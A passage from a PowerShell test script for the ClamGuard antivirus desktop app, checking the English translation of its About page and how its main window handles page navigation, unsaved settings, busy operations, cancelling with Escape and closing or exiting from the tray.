    if ($abForm -ne $null) { $abForm.Dispose() }
}
$abEnForm = $null
try {
    [ClamGuard.L10n]::Load('en')
    $abEnForm = New-Object System.Windows.Forms.Form
    $abEnForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $abEn = New-Object ClamGuard.AboutPage
    $abEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $abEnForm.Controls.Add($abEn)
    foreach ($c in (Get-Descendants $abEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($abEnForm)
    $abEn.OnPageShown()
    $abUntranslated = New-Object System.Collections.ArrayList
    $abTexts = @(Get-Descendants $abEn | ForEach-Object { [string]$_.Text }) + @($abEn.Subtitle, $abEn.Summary.Detail, $abEn.Summary.Pill.Text)
    foreach ($t in $abTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $t.Contains('Enlaces') -or $t.Contains('Licencia') -or $t.Contains('Creado') -or $t.Contains(' el ') -or $t.Contains(' de ') -or $t.Contains('Versi' + [char]0x00F3)) { [void]$abUntranslated.Add($t) }
    }
    $abCreditEn = "Continued by Christiam: a more complete rework built on David Casas's foundation, with new and improved features, and Windows Defender and ClamGuard working together for stronger security."
    Check 'Acerca de: credito a Christiam en ingles' ($abEn.Summary.Detail.Contains($abCreditEn) -and $abEn.Summary.Detail.Contains('Created by David Casas M')) $abEn.Summary.Detail
    Check 'Acerca de: todo traducido al ingles' ($abUntranslated.Count -eq 0 -and $abTexts.Count -gt 10) ("sin traducir: " + (($abUntranslated | Select-Object -First 4) -join ' / '))
} catch {
    Check 'Acerca de: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($abEnForm -ne $null) { $abEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
}

Section 'Interfaz: ventana principal'
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class CgTestUser32
{
    [DllImport("user32.dll")]
    public static extern bool EnableWindow(IntPtr hWnd, bool enable);
}
"@
$mfType = $asm.GetType('ClamGuard.MainForm')
$npi = [Reflection.BindingFlags]'NonPublic,Instance'
$script:unsavedAsks = 0
$askCancel = [Func[System.Windows.Forms.DialogResult]]{ $script:unsavedAsks++; [System.Windows.Forms.DialogResult]::Cancel }
$askNo = [Func[System.Windows.Forms.DialogResult]]{ $script:unsavedAsks++; [System.Windows.Forms.DialogResult]::No }
function Get-OffsetIn($c, $top) {
    # Posicion del control relativa al area cliente de $top.
    $x = 0; $y = 0
    while ($c -ne $null -and $c -ne $top) { $x += $c.Left; $y += $c.Top; $c = $c.Parent }
    return ,@($x, $y)
}
$mf = $null
try {
    # Arranca en modo bandeja (Opacity 0): nada parpadea en pantalla durante las pruebas.
    $mf = [ClamGuard.MainForm]::new($false, $null, $true)
    Check 'Ventana: empieza en Panel' ($mf.Pages.CurrentKey -eq 'panel' -and $mf.Nav.SelectedKey -eq 'panel')

    # Ventana parcialmente fuera del area de trabajo: se vuelve a meter dentro.
    $mf.WindowState = [System.Windows.Forms.FormWindowState]::Normal
    $wa = [System.Windows.Forms.Screen]::FromControl($mf).WorkingArea
    $mf.Left = $wa.Right - 200
    $mf.Top = $wa.Bottom - 200
    $mf.FitToWorkingAreaNow()
    $wa = [System.Windows.Forms.Screen]::FromControl($mf).WorkingArea
    Check 'Ventana: fuera del area de trabajo se recoloca dentro' ($wa.Contains($mf.Bounds)) "bounds=$($mf.Bounds) area=$wa"

    $ok = $mf.NavigateTo('settings', $true)
    $sp = $mf.Pages.Current
    Check 'Ventana: Ajustes se abre como pagina' ($ok -and $sp -is [ClamGuard.SettingsPage] -and $mf.Nav.SelectedKey -eq 'settings')
    $sp.Ask = $askYes

    $sp.RemovableToggle.Toggle()
    $mf.AskUnsaved = $askCancel
    $script:unsavedAsks = 0
    $ok = $mf.NavigateTo('panel', $true)
    Check 'Ventana: Cancelar al salir con cambios se queda en Ajustes' ((-not $ok) -and $mf.Pages.CurrentKey -eq 'settings' -and $mf.Nav.SelectedKey -eq 'settings' -and $sp.IsDirty -and $script:unsavedAsks -eq 1) "ok=$ok pagina=$($mf.Pages.CurrentKey) preguntas=$($script:unsavedAsks)"

    $mf.AskUnsaved = $askNo
    $ok = $mf.NavigateTo('panel', $true)
    Check 'Ventana: No al salir descarta y navega' ($ok -and $mf.Pages.CurrentKey -eq 'panel' -and $mf.Nav.SelectedKey -eq 'panel' -and -not $sp.IsDirty) "ok=$ok pagina=$($mf.Pages.CurrentKey) dirty=$($sp.IsDirty)"

    # Ocupado: no se pregunta ni se guarda; los cambios siguen pendientes.
    $setBusy = $mfType.GetMethod('SetBusy', $npi)
    $null = $mf.NavigateTo('settings', $true)
    $sp.RemovableToggle.Toggle()
    $script:unsavedAsks = 0
    $mf.AskUnsaved = $askCancel
    $setBusy.Invoke($mf, @($true, 'Prueba', $false))
    $ok = $mf.NavigateTo('panel', $true)
    Check 'Ventana: ocupado sale de Ajustes sin preguntar y conserva los cambios' ($ok -and $mf.Pages.CurrentKey -eq 'panel' -and $script:unsavedAsks -eq 0 -and $sp.IsDirty) "ok=$ok preguntas=$($script:unsavedAsks) dirty=$($sp.IsDirty)"
    Check 'Ventana: ocupado no se reinicia y Ajustes no deja guardar' ($mf.CanRestartNow() -eq $false -and $sp.SaveButton.Enabled -eq $false)
    $setBusy.Invoke($mf, @($false, 'Listo.', $false))
    Check 'Ventana: al terminar la operacion Ajustes deja guardar' ($sp.SaveButton.Enabled -eq $true)

    $null = $mf.NavigateTo('settings', $true)
    Check 'Ventana: no se reinicia con cambios sin guardar' ($mf.CanRestartNow() -eq $false)
    $sp.Discard()
    Check 'Ventana: sin cambios se puede reiniciar' ($mf.CanRestartNow() -eq $true)

    # Accion larga del servicio desde Ajustes (simulada): la ventana queda ocupada.
    $setRunningMf = [ClamGuard.PageBase].GetMethod('ReportActionRunning', $npi)
    $busyField = $mfType.GetField('_busy', $npi)
    $setRunningMf.Invoke($sp, @($true, 'Deteniendo el servicio residente...'))
    $busyDuring = [bool]$busyField.GetValue($mf)
    $restartDuring = $mf.CanRestartNow()
    $activityDuring = $mf.Nav.ActivityText
    $setRunningMf.Invoke($sp, @($false, $null))
    Check 'Ventana: una accion del servicio desde Ajustes ocupa la ventana y no deja reiniciar' ($busyDuring -and -not $restartDuring -and $activityDuring -eq 'Deteniendo el servicio residente...') "ocupada=$busyDuring reinicio=$restartDuring actividad=$activityDuring"
    Check 'Ventana: al terminar la accion del servicio la ventana queda libre' ((-not [bool]$busyField.GetValue($mf)) -and $mf.CanRestartNow() -and $mf.Nav.ActivityText -eq '' -and $sp.Enabled)

    # El fin de una accion de pagina solo libera lo que esa accion ocupo.
    $setBusy.Invoke($mf, @($true, 'Analizando...', $true))
    $setRunningMf.Invoke($sp, @($false, $null))
    $busyAfterStray = [bool]$busyField.GetValue($mf)
    $setBusy.Invoke($mf, @($false, 'Listo.', $false))
    Check 'Ventana: un fin de accion de pagina sin inicio no libera una operacion de la ventana' $busyAfterStray
    $setRunningMf.Invoke($sp, @($true, 'Deteniendo el servicio residente...'))
    $setBusy.Invoke($mf, @($true, 'Analizando...', $true))
    $setRunningMf.Invoke($sp, @($false, $null))
    $busyAfterTakeover = [bool]$busyField.GetValue($mf)
    $setBusy.Invoke($mf, @($false, 'Listo.', $false))
    Check 'Ventana: si una operacion de la ventana toma el control, el fin de la accion de pagina no la libera' $busyAfterTakeover

    $mf.Size = $mf.MinimumSize
    $sp.RemovableToggle.Toggle()
    $mf.PerformLayout()
    $navItems = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] })
    $navRect = $mf.Nav.ClientRectangle
    $outside = @($navItems | Where-Object { -not $navRect.Contains($_.Bounds) })
    $history = $navItems | Where-Object { $_.Key -eq 'history' }
    $settingsItem = $navItems | Where-Object { $_.Key -eq 'settings' }
    $last = $navItems | Sort-Object Bottom | Select-Object -Last 1
    $saveAt = Get-OffsetIn $sp.SaveButton $mf
    $client = $mf.ClientSize
    $saveInside = $saveAt[0] -ge 0 -and $saveAt[1] -ge 0 -and ($saveAt[0] + $sp.SaveButton.Width) -le $client.Width -and ($saveAt[1] + $sp.SaveButton.Height) -le $client.Height
    $saveShown = (Test-OwnVisible $sp.SaveButton) -and (Test-OwnVisible $sp.SaveButton.Parent)
    Check 'Ventana: en el tamano minimo el menu cabe y Guardar se ve' ($navItems.Count -eq 9 -and $outside.Count -eq 0 -and $last.Key -eq 'about' -and $history.Bottom -le $settingsItem.Top -and $saveInside -and $saveShown) "items=$($navItems.Count) fuera=$($outside.Count) ultimo=$($last.Key) guardar=$($saveAt -join ',') cliente=$client visible=$saveShown"

    # Salir con una tarea en curso: si Ajustes tiene cambios, el aviso dice que se pierden.
    $busyMsg = $mfType.GetMethod('BusyExitMessage', $npi)
    $msgDirty = [string]$busyMsg.Invoke($mf, @($true))
    $msgHide = [string]$busyMsg.Invoke($mf, @($false))
    $sp.Discard()
    $msgClean = [string]$busyMsg.Invoke($mf, @($true))
    Check 'Ventana: salir ocupado avisa de que se pierden los cambios de Ajustes' ($msgDirty.Contains('Ajustes') -and -not $msgHide.Contains('Ajustes') -and -not $msgClean.Contains('Ajustes')) "$msgDirty | $msgHide | $msgClean"

    $opField = $mfType.GetField('_operation', $npi)
    $cts = New-Object System.Threading.CancellationTokenSource
    $opField.SetValue($mf, $cts)
    $escArgs = [System.Windows.Forms.KeyEventArgs]::new([System.Windows.Forms.Keys]::Escape)
    $mfType.GetMethod('OnKeyDown', $npi).Invoke($mf, [object[]]@($escArgs))
    Check 'Ventana: Escape detiene la operacion desde Ajustes' ($mf.Pages.CurrentKey -eq 'settings' -and $cts.IsCancellationRequested)
    $opField.SetValue($mf, $null)

    # Cortafuegos es una pagina: se visita tambien con una operacion en curso.
    $null = $mf.NavigateTo('panel', $true)
    $fwItem = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] -and $_.Key -eq 'firewall' })[0]
    $mfType.GetMethod('ShowFirewall', $npi).Invoke($mf, @())
    $fwp = $mf.Pages.Current
    Check 'Ventana: Cortafuegos se abre como pagina' ($fwItem.IsPage -and $fwp -is [ClamGuard.FirewallPage] -and $mf.Pages.CurrentKey -eq 'firewall' -and $mf.Nav.SelectedKey -eq 'firewall') "pagina=$($mf.Pages.CurrentKey) menu=$($mf.Nav.SelectedKey)"
    $null = $mf.NavigateTo('panel', $true)
    $setBusy.Invoke($mf, @($true, 'Analizando...', $true))
    $okFw = $mf.NavigateTo('firewall', $true)
    $fwBusyOk = $okFw -and $mf.Pages.CurrentKey -eq 'firewall' -and $fwp.BusyNoticeShown -and -not $fwp.ApplyModeButton.Enabled -and -not $fwp.OpenPortButton.Enabled
    $setBusy.Invoke($mf, @($false, 'Listo.', $false))
    Check 'Ventana: ocupado se visita Cortafuegos con las acciones deshabilitadas y el aviso' $fwBusyOk
    Check 'Ventana: al terminar Cortafuegos habilita sus acciones' ((-not $fwp.BusyNoticeShown) -and $fwp.ApplyModeButton.Enabled)
    $null = $mf.NavigateTo('panel', $true)
    $btnFw = $mfType.GetField('_btnFirewall', $npi).GetValue($mf)
    $onClick.Invoke($btnFw, @([EventArgs]::Empty))
    Check 'Ventana: la tarjeta Abrir cortafuegos del Panel lleva a la pagina' ($mf.Pages.CurrentKey -eq 'firewall' -and $mf.Nav.SelectedKey -eq 'firewall')

    # IOC es una pagina: se visita con una operacion en curso, con las acciones deshabilitadas.
    $null = $mf.NavigateTo('panel', $true)
    $iItem = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] -and $_.Key -eq 'ioc' })[0]
    $mfType.GetMethod('ShowIoc', $npi).Invoke($mf, @())
    $ipm = $mf.Pages.Current
    Check 'Ventana: IOC se abre como pagina' ($iItem.IsPage -and $ipm -is [ClamGuard.IocPage] -and $mf.Pages.CurrentKey -eq 'ioc' -and $mf.Nav.SelectedKey -eq 'ioc' -and $ipm.IndicatorsChanged -ne $null) "pagina=$($mf.Pages.CurrentKey) menu=$($mf.Nav.SelectedKey)"
    $null = $mf.NavigateTo('panel', $true)
    $setBusy.Invoke($mf, @($true, 'Analizando...', $true))
    $btnIoc = $mfType.GetField('_btnIoc', $npi).GetValue($mf)
    $iocCardEnabled = $btnIoc.Enabled
    $onClick.Invoke($btnIoc, @([EventArgs]::Empty))
    $iBusyOk = $mf.Pages.CurrentKey -eq 'ioc' -and $ipm.BusyNoticeShown -and -not $ipm.SearchButton.Enabled -and -not $ipm.UpdateButton.Enabled
    $setBusy.Invoke($mf, @($false, 'Listo.', $false))
    Check 'Ventana: ocupado la tarjeta Buscar IOCs lleva a la pagina con el aviso' ($iocCardEnabled -and $iBusyOk) "tarjeta=$iocCardEnabled pagina=$($mf.Pages.CurrentKey)"
    Check 'Ventana: al terminar IOC habilita sus acciones' ((-not $ipm.BusyNoticeShown) -and $ipm.SearchButton.Enabled)
    $null = $mf.NavigateTo('panel', $true)
    $onClick.Invoke($btnIoc, @([EventArgs]::Empty))
    Check 'Ventana: la tarjeta Buscar IOCs del Panel lleva a la pagina' ($mf.Pages.CurrentKey -eq 'ioc' -and $mf.Nav.SelectedKey -eq 'ioc')

    # Auditoria es una pagina: se visita con una operacion en curso, con las acciones deshabilitadas.
    $null = $mf.NavigateTo('panel', $true)
    $aItem = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] -and $_.Key -eq 'audit' })[0]
    $mfType.GetMethod('ShowAudit', $npi).Invoke($mf, @())
    $apm = $mf.Pages.Current
    Check 'Ventana: Auditoria se abre como pagina' ($aItem.IsPage -and $apm -is [ClamGuard.AuditPage] -and $mf.Pages.CurrentKey -eq 'audit' -and $mf.Nav.SelectedKey -eq 'audit') "pagina=$($mf.Pages.CurrentKey) menu=$($mf.Nav.SelectedKey)"
    $null = $mf.NavigateTo('panel', $true)
    $setBusy.Invoke($mf, @($true, 'Analizando...', $true))
    $btnAudit = $mfType.GetField('_btnAudit', $npi).GetValue($mf)
    $auditCardEnabled = $btnAudit.Enabled
    $onClick.Invoke($btnAudit, @([EventArgs]::Empty))
    $aBusyOk = $mf.Pages.CurrentKey -eq 'audit' -and $apm.BusyNoticeShown -and -not $apm.ApplyButton.Enabled -and -not $apm.EnableButton.Enabled -and -not $apm.ReadEventsButton.Enabled
    $setBusy.Invoke($mf, @($false, 'Listo.', $false))
    Check 'Ventana: ocupado la tarjeta Abrir auditoria lleva a la pagina con el aviso' ($auditCardEnabled -and $aBusyOk) "tarjeta=$auditCardEnabled pagina=$($mf.Pages.CurrentKey)"
    Check 'Ventana: al terminar Auditoria habilita sus acciones' ((-not $apm.BusyNoticeShown) -and $apm.ApplyButton.Enabled)
    $null = $mf.NavigateTo('panel', $true)
    $onClick.Invoke($btnAudit, @([EventArgs]::Empty))
    Check 'Ventana: la tarjeta Abrir auditoria del Panel lleva a la pagina' ($mf.Pages.CurrentKey -eq 'audit' -and $mf.Nav.SelectedKey -eq 'audit')

    # Historial y Acerca de son paginas (ya no ventanas).
    $null = $mf.NavigateTo('panel', $true)
    $hItem = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] -and $_.Key -eq 'history' })[0]
    $abItem = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] -and $_.Key -eq 'about' })[0]
    Check 'Ventana: Historial y Acerca de son paginas del menu' ($hItem.IsPage -and $abItem.IsPage)
    Check 'Ventana: ya no hay ventana Acerca de' ($mfType.GetMethod('ShowAbout', $npi) -eq $null -and $mfType.GetMethod('AddAboutLink', [Reflection.BindingFlags]'NonPublic,Static') -eq $null)
    $okH = $mf.NavigateTo('history', $true)
    $hpm = $mf.Pages.Current
    Check 'Ventana: Historial se abre como pagina' ($okH -and $hpm -is [ClamGuard.HistoryPage] -and $mf.Pages.CurrentKey -eq 'history' -and $mf.Nav.SelectedKey -eq 'history') "pagina=$($mf.Pages.CurrentKey)"
    $okA = $mf.NavigateTo('about', $true)
    Check 'Ventana: Acerca de se abre como pagina' ($okA -and $mf.Pages.Current -is [ClamGuard.AboutPage] -and $mf.Nav.SelectedKey -eq 'about')
    # Herramientas: pagina del menu entre Historial y Ajustes (no se analiza ni se limpia nada real).
    $tItem = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] -and $_.Key -eq 'tools' })[0]
    $sItem = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] -and $_.Key -eq 'settings' })[0]
    $okT = $mf.NavigateTo('tools', $true)
    $tpm = $mf.Pages.Current
    Check 'Ventana: Herramientas se abre como pagina' ($okT -and $tItem -ne $null -and $tItem.IsPage -and $tpm -is [ClamGuard.ToolsPage] -and $mf.Pages.CurrentKey -eq 'tools' -and $mf.Nav.SelectedKey -eq 'tools') "pagina=$($mf.Pages.CurrentKey) menu=$($mf.Nav.SelectedKey)"
    Check 'Ventana: Herramientas va despues de Historial y antes de Ajustes' ($tItem -ne $null -and $tItem.Top -gt $hItem.Top -and $tItem.Bottom -le $sItem.Top -and $tItem.Text -eq 'Herramientas') "herramientas=$($tItem.Top) historial=$($hItem.Top) ajustes=$($sItem.Top)"
    Check 'Ventana: Herramientas usa el ejecutor real sin analizar al abrirse' ($tpm.Runner -is [ClamGuard.RealToolRunner] -and -not $tpm.ToolRunning -and $tpm.CleanupList.Items.Count -eq 0)
    $null = $mf.NavigateTo('panel', $true)
    $setBusy.Invoke($mf, @($true, 'Analizando...', $true))
    $okHb = $mf.NavigateTo('history', $true)
    $hBusyOk = $okHb -and $mf.Pages.CurrentKey -eq 'history' -and $hpm.AppBusy -and $hpm.ExportCsvButton.Enabled -and $hpm.List.Enabled
    $hBefore = $hpm.RecordCount
    [ClamGuard.ThreatHistory]::Add('C:\pruebas\ventana.exe', 'Win.Test.Ventana-1', 'cuarentena', '')
    $setBusy.Invoke($mf, @($false, 'Listo.', $false))
    Check 'Ventana: ocupado se visita Historial con sus acciones disponibles' $hBusyOk
    Check 'Ventana: al terminar el analisis el Historial muestra la deteccion nueva' ($hpm.RecordCount -eq $hBefore + 1) "antes=$hBefore despues=$($hpm.RecordCount)"
    # El enlace Historial de amenazas del Panel lleva a la pagina.
    $null = $mf.NavigateTo('panel', $true)
    $hLink = @(Get-Descendants $mf.Pages.Get('panel') | Where-Object { $_ -is [System.Windows.Forms.LinkLabel] -and $_.Text -eq 'Historial de amenazas' })
    if ($hLink.Count -gt 0) { $onLinkClicked.Invoke($hLink[0], [object[]]@([System.Windows.Forms.LinkLabelLinkClickedEventArgs]::new($hLink[0].Links[0]))) }
    Check 'Ventana: el enlace Historial de amenazas del Panel lleva a la pagina' ($hLink.Count -eq 1 -and $mf.Pages.CurrentKey -eq 'history' -and $mf.Nav.SelectedKey -eq 'history') "enlaces=$($hLink.Count) pagina=$($mf.Pages.CurrentKey)"
    # Pulsar el aviso de amenaza de la bandeja lleva al Historial; los demas avisos no.
    $null = $mf.NavigateTo('panel', $true)
    $balloonField = $mfType.GetField('_balloonShowsThreat', $npi)
    $balloonField.SetValue($mf, $false)
    $mf.NavigateForBalloon()
    $afterInfo = $mf.Pages.CurrentKey
    $balloonField.SetValue($mf, $true)
    $mf.NavigateForBalloon()
    Check 'Ventana: el aviso de amenaza lleva al Historial' ($afterInfo -eq 'panel' -and $mf.Pages.CurrentKey -eq 'history') "info=$afterInfo amenaza=$($mf.Pages.CurrentKey)"
    # Sin icono de bandeja (no se muestra ningun aviso real durante las pruebas).
    $trayField = $mfType.GetField('_tray', $npi)
    $trayKeep = $trayField.GetValue($mf)
    $trayField.SetValue($mf, $null)
    try { $mfType.GetMethod('ShowTrayBalloon', $npi).Invoke($mf, @('ClamGuard', 'Prueba')) } finally { $trayField.SetValue($mf, $trayKeep) }
    Check 'Ventana: un aviso normal ya no lleva al Historial' (-not [bool]$balloonField.GetValue($mf))
    $null = $mf.NavigateTo('panel', $true)

    # Cuarentena es una pagina: se visita y funciona tambien con una operacion en curso.
    $null = $mf.NavigateTo('panel', $true)
    $qItem = @($mf.Nav.Controls | Where-Object { $_ -is [ClamGuard.NavItem] -and $_.Key -eq 'quarantine' })[0]
    $mfType.GetMethod('ShowQuarantine', $npi).Invoke($mf, @())
    $qpm = $mf.Pages.Current
    Check 'Ventana: Cuarentena se abre como pagina' ($qItem.IsPage -and $qpm -is [ClamGuard.QuarantinePage] -and $mf.Pages.CurrentKey -eq 'quarantine' -and $mf.Nav.SelectedKey -eq 'quarantine' -and $qpm.QuarantineChanged -ne $null) "pagina=$($mf.Pages.CurrentKey) menu=$($mf.Nav.SelectedKey)"
    $null = $mf.NavigateTo('panel', $true)
    $setBusy.Invoke($mf, @($true, 'Analizando...', $true))
    $okQ = $mf.NavigateTo('quarantine', $true)
    $qBusyOk = $okQ -and $mf.Pages.CurrentKey -eq 'quarantine' -and $qpm.AppBusy -and $qpm.RefreshButton.Enabled -and $qpm.List.Enabled
    $setBusy.Invoke($mf, @($false, 'Listo.', $false))
    Check 'Ventana: ocupado se visita Cuarentena con sus acciones disponibles' $qBusyOk
    # Abrir cuarentena desde Ajustes lleva a la pagina (preguntando si hay cambios sin guardar).
    $null = $mf.NavigateTo('settings', $true)
    $onClick.Invoke($sp.OpenQuarantineButton, @([EventArgs]::Empty))
    Check 'Ventana: Abrir cuarentena de Ajustes lleva a la pagina' ($mf.Pages.CurrentKey -eq 'quarantine' -and $mf.Nav.SelectedKey -eq 'quarantine')
    $null = $mf.NavigateTo('settings', $true)
    $sp.RemovableToggle.Toggle()
    $mf.AskUnsaved = $askCancel
    $script:unsavedAsks = 0
    $onClick.Invoke($sp.OpenQuarantineButton, @([EventArgs]::Empty))
    Check 'Ventana: Abrir cuarentena con cambios en Ajustes pregunta antes' ($mf.Pages.CurrentKey -eq 'settings' -and $script:unsavedAsks -eq 1 -and $sp.IsDirty) "pagina=$($mf.Pages.CurrentKey) preguntas=$($script:unsavedAsks)"
    $sp.Discard()

    $null = $mf.NavigateTo('panel', $true)
    $disk = [ClamGuard.AppSettings]::Load()
    $disk.ScanRemovableDrives = -not $disk.ScanRemovableDrives
    $disk.Save()
    $null = $mf.NavigateTo('settings', $true)
    Check 'Ventana: Ajustes sin cambios relee la configuracion al mostrarse' ($sp.RemovableToggle.Checked -eq $disk.ScanRemovableDrives -and -not $sp.IsDirty) "toggle=$($sp.RemovableToggle.Checked) disco=$($disk.ScanRemovableDrives)"
    $disk.ScanRemovableDrives = $origRemovable
    $disk.Save()
    $sp.Discard()

    # Salir o cerrar con acciones de pagina en marcha.
    $script:exitMsgs = New-Object System.Collections.ArrayList
    $script:exitAnswer = [System.Windows.Forms.DialogResult]::No
    $mf.Ask = [Func[string, string, System.Windows.Forms.MessageBoxButtons, System.Windows.Forms.MessageBoxIcon, System.Windows.Forms.DialogResult]]{ param($t, $c, $b, $i) [void]$script:exitMsgs.Add([string]$t); $script:exitAnswer }
    $closingMethod = $mfType.GetMethod('OnFormClosing', $npi, $null, [Type[]]@([object], [System.Windows.Forms.FormClosingEventArgs]), $null)
    $allowCloseField = $mfType.GetField('_allowClose', $npi)
    $waitText = 'Hay una acci' + [char]0x00F3 + 'n en curso. Espera a que termine y vuelve a intentarlo.'
    function Invoke-MfClosing($reason) {
        $ev = [System.Windows.Forms.FormClosingEventArgs]::new($reason, $false)
        $null = $closingMethod.Invoke($mf, [object[]]@($mf, $ev))
        return $ev
    }
    # Sin residente (salvo donde se diga): cerrar sale de verdad.
    $mf.ResidentRunningCheck = [Func[bool]]{ $false }
    $mfType.GetField('_trayHintShown', $npi).SetValue($mf, $true)
    # Accion de Ajustes (servicio): no se puede cancelar, hay que esperar.
    $setRunningMf.Invoke($sp, @($true, 'Deteniendo el servicio residente...'))
    $script:exitMsgs.Clear()
    $exitBlocked = $mf.PageWorkBlocksExit()
    $ev = Invoke-MfClosing ([System.Windows.Forms.CloseReason]::UserClosing)
    $exitMsg = if ($script:exitMsgs.Count -gt 0) { $script:exitMsgs[0] } else { '' }
    $evShutdown = Invoke-MfClosing ([System.Windows.Forms.CloseReason]::WindowsShutDown)
    $allowCloseField.SetValue($mf, $false)
    $setRunningMf.Invoke($sp, @($false, $null))
    Check 'Ventana: cerrar con una accion de pagina que no se cancela pide esperar' ($exitBlocked -and $ev.Cancel -and $script:exitMsgs.Count -eq 1 -and $exitMsg -eq $waitText -and -not $evShutdown.Cancel) "bloquea=$exitBlocked cancelado=$($ev.Cancel) mensajes=$($script:exitMsgs -join ' | ') apagado=$($evShutdown.Cancel)"
    Check 'Ventana: al terminar la accion ya no se bloquea la salida' (-not $mf.PageWorkBlocksExit())

    # Con el residente activo, cerrar con una accion que no se cancela solo oculta la ventana.
    $mf.ResidentRunningCheck = [Func[bool]]{ $true }
    $mf.Show()
    $setRunningMf.Invoke($sp, @($true, 'Deteniendo el servicio residente...'))
    $script:exitMsgs.Clear()
    $ev = Invoke-MfClosing ([System.Windows.Forms.CloseReason]::UserClosing)
    $hidVisible = $mf.Visible
    $hidRunning = $sp.ActionRunning
    $setRunningMf.Invoke($sp, @($false, $null))
    Check 'Ventana: con el residente activo cerrar con una accion de pagina oculta sin preguntar' ($ev.Cancel -and -not $hidVisible -and $hidRunning -and $script:exitMsgs.Count -eq 0 -and -not $mf.IsDisposed -and -not [bool]$allowCloseField.GetValue($mf)) "cancelado=$($ev.Cancel) visible=$hidVisible mensajes=$($script:exitMsgs -join ' | ')"
    $mf.ResidentRunningCheck = [Func[bool]]{ $false }

    # Salir desde la bandeja: un segundo Salir no empieza otra salida y cada salida abortada libera la guarda.
    $exitingField = $mfType.GetField('_exiting', $npi)
    $trayExit = $mfType.GetMethod('TrayExit', $npi)
    $exitingField.SetValue($mf, $true)
    $script:exitMsgs.Clear()
    $null = $trayExit.Invoke($mf, @())
    $reentrantMsgs = $script:exitMsgs.Count
    $exitingField.SetValue($mf, $false)
    $setRunningMf.Invoke($sp, @($true, 'Deteniendo el servicio residente...'))
    $null = $trayExit.Invoke($mf, @())
    $setRunningMf.Invoke($sp, @($false, $null))
    Check 'Ventana: Salir de la bandeja no se repite mientras sale y libera la guarda al abortar' ($reentrantMsgs -eq 0 -and $script:exitMsgs.Count -eq 1 -and $script:exitMsgs[0] -eq $waitText -and -not [bool]$exitingField.GetValue($mf) -and -not $mf.IsDisposed) "repetida=$reentrantMsgs mensajes=$($script:exitMsgs.Count) guarda=$($exitingField.GetValue($mf))"

    # Cuarentena restaurando: no se reinicia ni se sale.
    $qpmWorking = [ClamGuard.QuarantinePage].GetMethod('SetWorking', $npi)
    $qpmWorking.Invoke($qpm, @($true))
    $null = $mf.NavigateTo('panel', $true)
    $script:exitMsgs.Clear()
    $qRestart = $mf.CanRestartNow()
    $qBlocks = $mf.PageWorkBlocksExit()
    $ev = Invoke-MfClosing ([System.Windows.Forms.CloseReason]::UserClosing)
    $qpmWorking.Invoke($qpm, @($false))
    Check 'Ventana: con la cuarentena restaurando (en otra pagina) no se reinicia ni se cierra' ((-not $qRestart) -and $qBlocks -and $ev.Cancel -and $script:exitMsgs.Count -eq 1 -and $script:exitMsgs[0] -eq $waitText -and $mf.CanRestartNow()) "reinicio=$qRestart bloquea=$qBlocks mensajes=$($script:exitMsgs.Count)"

    # Busqueda de IOC: se puede cancelar; Escape la detiene y al cerrar se pregunta y se cancela.
    $ipmType = [ClamGuard.IocPage]
    $null = $mf.NavigateTo('ioc', $true)
    $ipmSearching = $ipmType.GetField('_searching', $npi)
    $ipmCts = $ipmType.GetField('_cts', $npi)
    $ctsI = New-Object System.Threading.CancellationTokenSource
    $ipmSearching.SetValue($ipm, $true)
    $ipmCts.SetValue($ipm, $ctsI)
    $setRunningMf.Invoke($ipm, @($true, 'Buscando IOCs...'))
    $iBusy = [bool]$busyField.GetValue($mf)
    $iBlocks = $mf.PageWorkBlocksExit()
    $script:exitMsgs.Clear()
    $script:exitAnswer = [System.Windows.Forms.DialogResult]::No
    $ev = Invoke-MfClosing ([System.Windows.Forms.CloseReason]::UserClosing)
    Check 'Ventana: cerrar durante una busqueda de IOC pregunta y con No no la cancela' ($iBusy -and -not $iBlocks -and $ev.Cancel -and $script:exitMsgs.Count -eq 1 -and $script:exitMsgs[0].Contains('se cancelar') -and -not $ctsI.IsCancellationRequested) "ocupada=$iBusy bloquea=$iBlocks mensajes=$($script:exitMsgs -join ' | ')"
    $mfType.GetMethod('OnKeyDown', $npi).Invoke($mf, [object[]]@([System.Windows.Forms.KeyEventArgs]::new([System.Windows.Forms.Keys]::Escape)))
    Check 'Ventana: Escape detiene la busqueda de IOC de la pagina actual' $ctsI.IsCancellationRequested
    $ctsI2 = New-Object System.Threading.CancellationTokenSource
    $ipmCts.SetValue($ipm, $ctsI2)
    $ipmType.GetField('_cancelRequested', $npi).SetValue($ipm, $false)
    $script:exitMsgs.Clear()
    $script:exitAnswer = [System.Windows.Forms.DialogResult]::Yes
    $ev = Invoke-MfClosing ([System.Windows.Forms.CloseReason]::UserClosing)
    $allowCloseField.SetValue($mf, $false)
    Check 'Ventana: cerrar durante una busqueda de IOC con Si la cancela' ($script:exitMsgs.Count -eq 1 -and $ctsI2.IsCancellationRequested) "mensajes=$($script:exitMsgs.Count)"
    # Con el residente activo y solo una busqueda de IOC: se oculta sin preguntar y la busqueda sigue.
    $ctsI3 = New-Object System.Threading.CancellationTokenSource
    $ipmCts.SetValue($ipm, $ctsI3)
    $mf.ResidentRunningCheck = [Func[bool]]{ $true }
    $mf.Show()
    $script:exitMsgs.Clear()
    $iBlocks3 = $mf.PageWorkBlocksExit()
    $ev = Invoke-MfClosing ([System.Windows.Forms.CloseReason]::UserClosing)
    $iHidVisible = $mf.Visible
